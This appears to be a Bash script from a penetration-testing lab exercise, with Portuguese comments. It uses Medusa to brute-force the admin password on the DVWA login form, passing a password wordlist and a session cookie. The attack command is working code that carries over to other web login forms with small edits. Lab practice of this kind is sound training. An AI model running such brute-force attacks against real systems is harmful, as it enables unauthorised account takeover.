#!/usr/bin/env bash
#
# dvwa_bruteforce.sh
# Cenario 2 - Automacao de tentativas no formulario de login do DVWA com Medusa
#
# Uso: ./dvwa_bruteforce.sh <IP_ALVO> <PHPSESSID>
# Exemplo: ./dvwa_bruteforce.sh 192.168.56.102 abc123def456
#
# Como obter o PHPSESSID:
#   1. Acesse o DVWA pelo navegador e faca login manualmente uma vez (ou so acesse a pagina de login).
#   2. Abra as ferramentas de desenvolvedor do navegador (F12) > Aba "Armazenamento"/"Cookies".
#   3. Copie o valor do cookie PHPSESSID da sessao atual.
#   4. Confirme que o nivel de seguranca do DVWA esta como "Low" (DVWA Security).
#
# Ajuste o caminho do formulario e a mensagem de falha (F=...) de acordo com a
# versao do seu DVWA (login.php ou vulnerabilities/brute/).
#
# ATENCAO: use apenas contra alvos proprios/autorizados (laboratorio isolado).

set -euo pipefail

TARGET="${1:?Informe o IP do alvo. Ex: ./dvwa_bruteforce.sh 192.168.56.102 <PHPSESSID>}"
SESSION="${2:?Informe o valor do cookie PHPSESSID.}"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
WORDLISTS_DIR="$SCRIPT_DIR/../wordlists"

echo "[*] Alvo: $TARGET"
echo "[*] Usando sessao: PHPSESSID=$SESSION; security=low"

medusa -h "$TARGET" \
  -u admin \
  -P "$WORDLISTS_DIR/passwords.txt" \
  -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -m COOKIE:"security=low; PHPSESSID=$SESSION"
